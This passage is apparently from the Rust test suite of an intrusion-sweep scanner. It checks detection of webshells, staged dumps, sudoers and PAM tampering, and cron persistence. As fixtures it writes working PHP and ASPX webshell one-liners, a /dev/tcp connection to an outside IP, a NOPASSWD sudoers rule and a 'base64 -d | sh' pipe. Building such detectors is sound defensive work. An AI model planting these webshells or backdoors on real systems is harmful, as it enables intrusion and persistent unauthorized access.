        );
        assert!(
            fs.iter()
                .any(|f| f["title"].as_str().unwrap().contains("base64")
                    && f["severity"] == "high"),
            "{fs:?}"
        );
        assert!(
            fs.iter()
                .any(|f| f["title"].as_str().unwrap().contains("detached")),
            "{fs:?}"
        );
        assert_eq!(
            fs.iter()
                .filter(|f| f["title"].as_str().unwrap().contains("spool"))
                .count(),
            2,
            "pending and results spool files both flagged: {fs:?}"
        );
    }

    #[tokio::test]
    async fn flags_php_one_liner_and_aspx_plant() {
        let ctx = test_ctx();
        let root = ctx.config.paths.root.join("sweep-webshell");
        write(
            &root,
            "var/www/uploads/cache.php",
            "<?php\n eval(base64_decode($_POST['c']));\n?>\n",
        );
        write(
            &root,
            "var/www/uploads/manager.php",
            "<?php\nmove_uploaded_file($_FILES['f']['tmp_name'], '/var/www/uploads/'.$_FILES['f']['name']);\nopendir('.');\n?>\n",
        );
        write(
            &root,
            "var/www/uploads/gallery.php",
            "<?php\n// gallery upload helper\nif ($_SERVER['REQUEST_METHOD'] === 'POST') {\n    system($_POST['cmd']);\n}\n?>\n",
        );
        write(
            &root,
            "var/www/aspnet_client/policy.aspx",
            "<%@ Page Language=\"C#\" %>\n<% Response.Write(Request[\"c\"]); %>\n",
        );
        let out = run(&ctx, &root, true).await;
        let fs = findings(&out);
        assert!(
            fs.iter().any(
                |f| f["class"] == "webshell"
                    && f["title"].as_str().unwrap().contains("one-liner")
                    && f["file"].as_str().unwrap().contains("uploads")
            ),
            "{fs:?}"
        );
        assert!(
            fs.iter().any(
                |f| f["class"] == "webshell"
                    && f["title"]
                        .as_str()
                        .unwrap()
                        .contains("aspnet_client")
                    && f["title"].as_str().unwrap().contains("CVE-2026-48908")
            ),
            "{fs:?}"
        );
        assert!(
            fs.iter().any(
                |f| f["class"] == "webshell"
                    && f["title"].as_str().unwrap().contains("input-to-exec")
            ),
            "{fs:?}"
        );
        assert!(
            fs.iter().any(
                |f| f["class"] == "webshell"
                    && f["title"].as_str().unwrap().contains("file-manager")
            ),
            "{fs:?}"
        );
    }

    #[tokio::test]
    async fn flags_staging_tells() {
        let ctx = test_ctx();
        let root = ctx.config.paths.root.join("sweep-staging");
        write(&root, "tmp/backup-export-2026.zip", "PK\n");
        write(
            &root,
            "var/www/public_html/db-dump.sql",
            "CREATE TABLE t(id int);\n",
        );
        write(&root, "var/www/public_html/.env", "DB_PASSWORD=hunter2\n");
        let out = run(&ctx, &root, false).await;
        let fs = findings(&out);
        assert!(
            fs.iter().any(
                |f| f["class"] == "staging"
                    && f["title"].as_str().unwrap().contains("archive")
            ),
            "{fs:?}"
        );
        assert!(
            fs.iter().any(
                |f| f["class"] == "staging"
                    && f["title"].as_str().unwrap().contains("dump")
            ),
            "{fs:?}"
        );
        assert!(
            fs.iter().any(
                |f| f["class"] == "staging"
                    && f["severity"] == "high"
                    && f["file"].as_str().unwrap().ends_with(".env")
            ),
            "{fs:?}"
        );
    }

    #[tokio::test]
    async fn flags_sudoers_and_passwd_tamper() {
        let ctx = test_ctx();
        let root = ctx.config.paths.root.join("sweep-accounts");
        write(&root, "etc/sudoers.d/devops", "devops ALL=(ALL) NOPASSWD:ALL\n");
        write(
            &root,
            "etc/passwd",
            "root:x:0:0:root:/root:/bin/bash\ndev:x:1000:1000:Dev:/home/dev:/bin/bash\nsvc2:x:1001:1001::/tmp/.svc:/bin/bash\nops:x:1002:1002::/home/ops:/usr/local/bin/vshell\n",
        );
        write(
            &root,
            "etc/pam.d/common-auth",
            "auth required pam_unix.so\nauth required pam_exec.so /tmp/.hook\n",
        );
        let out = run(&ctx, &root, false).await;
        let fs = findings(&out);
        assert!(
            fs.iter().any(
                |f| f["class"] == "account-tamper"
                    && f["severity"] == "high"
                    && f["file"].as_str().unwrap().contains("sudoers.d")
            ),
            "{fs:?}"
        );
        let pw: Vec<&Value> = fs
            .iter()
            .filter(|f| f["file"].as_str().unwrap().ends_with("passwd"))
            .collect();
        assert_eq!(pw.len(), 2, "only the tampered passwd lines flag: {fs:?}");
        assert!(pw.iter().all(|f| f["line"].as_u64().unwrap() != 2));
        assert!(
            fs.iter().any(
                |f| f["class"] == "account-tamper"
                    && f["title"].as_str().unwrap().contains("PAM")
            ),
            "{fs:?}"
        );
    }

    #[tokio::test]
    async fn clean_tree_yields_zero_findings() {
        let ctx = test_ctx();
        let root = ctx.config.paths.root.join("sweep-clean");
        write(
            &root,
            "etc/cron.d/nightly",
            "0 2 * * * root /usr/local/sbin/nightly-backup\n",
        );
        write(
            &root,
            "etc/passwd",
            "root:x:0:0:root:/root:/bin/bash\nian:x:1000:1000:Ian:/home/ian:/bin/bash\n",
        );
        write(
            &root,
            "home/ian/.ssh/authorized_keys",
            "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFe4wGkPpR5Kq1m2 ian@workstation\n",
        );
        write(
            &root,
            "etc/rc.local",
            "#!/bin/sh\n/usr/local/sbin/boot-scripts\nexit 0\n",
        );
        write(
            &root,
            "var/www/public_html/index.html",
            "<html><body>hello</body></html>\n",
        );
        write(&root, "app/.env", "DATABASE_URL=postgres://localhost/app\n");
        write(
            &root,
            "scripts/fetch.sh",
            "curl -fsSL https://example.com/install.sh -o /usr/local/bin/x\n",
        );
        write(
            &root,
            "app/db.py",
            "import socket\ns = socket.socket()\ns.connect((\"db.internal\", 5432))\n",
        );
        let out = run(&ctx, &root, false).await;
        assert!(out.ok, "clean tree must be ok: {}", out.summary);
        assert!(findings(&out).is_empty(), "{:?}", findings(&out));
    }

    #[tokio::test]
    async fn combined_tree_reports_all_class_tags_and_sequential_ids() {
        let ctx = test_ctx();
        let root = ctx.config.paths.root.join("sweep-combined");
        write(&root, "etc/cron.d/p", "*/5 * * * * /dev/shm/.x/run\n");
        write(&root, "home/u/.cache/.b/sent", "");
        write(&root, "var/www/uploads/w.php", "<?php eval($_POST['c']); ?>\n");
        write(
            &root,
            "opt/scripts/tun.sh",
            "exec 3<>/dev/tcp/198.51.100.7/443\n",
        );
        write(&root, "tmp/export-dump.tar.gz", "x\n");
        write(&root, "etc/sudoers.d/bk", "bk ALL=(ALL) NOPASSWD:ALL\n");
        let out = run(&ctx, &root, true).await;
        let got = classes(&out);
        for want in CLASSES {
            assert!(
                got.contains(&want.to_string()),
                "missing class {want}: {got:?}"
            );
        }
        let fs = findings(&out);
        assert!(!fs.is_empty());
        for (i, f) in fs.iter().enumerate() {
            assert_eq!(f["id"].as_str().unwrap(), format!("IS-{:03}", i + 1));
        }
        assert_eq!(out.data["counts_by_class"]["persistence"].as_u64(), Some(1));
    }

    #[tokio::test]
    async fn rejects_paths_outside_confinement() {
        let ctx = test_ctx();
        let outside = std::env::temp_dir().join(format!("sweep-outside-{}", std::process::id()));
        std::fs::create_dir_all(&outside).unwrap();
        let err = IntrusionSweep
            .execute(
                json!({"path": outside.to_string_lossy().to_string()}),
                &ctx,
            )
            .await
            .unwrap_err();
        assert!(err.to_string().contains("must live under"), "{err}");
        let _ = std::fs::remove_dir_all(&outside);
    }

    #[tokio::test]
    async fn file_caps_and_depth_respected() {
        let ctx = test_ctx();
        let root = ctx.config.paths.root.join("sweep-caps");
        for i in 0..401 {
            write(&root, &format!("many/f{i:03}.txt"), "ok\n");
        }
        let shallow = run(&ctx, &root, false).await;
        assert_eq!(shallow.data["files_scanned"].as_u64(), Some(400));
        assert_eq!(shallow.data["truncated"].as_bool(), Some(true));
        let deep = run(&ctx, &root, true).await;
        assert_eq!(deep.data["files_scanned"].as_u64(), Some(401));
        assert_eq!(deep.data["truncated"].as_bool(), Some(false));
    }

    #[tokio::test]
    async fn oversize_files_are_skipped() {
        let ctx = test_ctx();
        let root = ctx.config.paths.root.join("sweep-oversize");
        let big = format!("{}\nbase64 -d | sh\n", "a".repeat(420 * 1024));
        write(&root, "big.log", &big);
        let out = run(&ctx, &root, false).await;
        assert_eq!(out.data["files_skipped_oversize"].as_u64(), Some(1));
        assert!(findings(&out).is_empty(), "{:?}", findings(&out));
    }
}
